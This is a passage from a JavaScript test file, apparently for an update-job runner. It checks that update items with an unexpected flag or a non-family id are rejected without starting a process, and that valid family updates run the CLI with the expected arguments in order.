        update: ["idu-pi", "update", "--gentle-ai"],
    });
    const nonFamily = feedItem({
        id: "npm:x",
        name: "x",
        update: ["idu-pi", "update", "--x"],
    });
    const invalid = await makeStack(t, { items: [wrongFlag, nonFamily] });

    const rejected = invalid.jobs.start({ ids: [wrongFlag.id, nonFamily.id] });
    await waitFor(() => invalid.jobs.get(rejected.id).status === "done");
    const rejectedRecord = invalid.jobs.get(rejected.id);
    assert.equal(rejectedRecord.items[0].status, "failed");
    assert.equal(rejectedRecord.items[0].code, "UPDATES_BAD_ARGV");
    assert.equal(rejectedRecord.items[1].status, "failed");
    assert.equal(rejectedRecord.items[1].code, "UPDATES_BAD_ARGV");
    assert.equal(invalid.exec.calls.length, 0, "neither item starts a process");

    const validIduPi = feedItem({
        id: "family:idu-pi",
        name: "idu-pi",
        installed: "2.3.0",
        latest: "2.4.0",
        update: ["idu-pi", "update", "--idupi"],
    });
    const validEngram = feedItem({
        id: "family:engram",
        name: "engram",
        installed: "1.0.0",
        latest: "1.1.0",
        update: ["idu-pi", "update", "--engram"],
    });
    const validGentleAi = feedItem({
        id: "family:gentle-ai",
        name: "gentle-ai",
        installed: "1.0.0",
        latest: "1.1.0",
        update: ["idu-pi", "update", "--gentle-ai"],
    });
    const valid = await makeStack(t, {
        items: [validIduPi, validEngram, validGentleAi],
        onRefresh: () => ({ items: [] }),
    });

    const applied = valid.jobs.start({
        ids: [validIduPi.id, validEngram.id, validGentleAi.id],
    });
    const expected = [
        [IDUPI_CLI_JS, "update", "--idupi"],
        [IDUPI_CLI_JS, "update", "--engram"],
        [IDUPI_CLI_JS, "update", "--gentle-ai"],
    ];
    for (let index = 0; index < expected.length; index += 1) {
        await waitFor(() => valid.exec.calls.length === index + 1);
        assert.equal(valid.exec.calls[index].file, process.execPath);
        assert.deepEqual(valid.exec.calls[index].args, expected[index]);
        finish(valid.exec.calls[index]);
    }
    await waitFor(() => valid.jobs.get(applied.id).status === "done");
    assert.deepEqual(
        valid.jobs.get(applied.id).items.map((item) => item.status),
        ["applied", "applied", "applied"],
    );
    assert.equal(valid.exec.calls.length, 3);
});
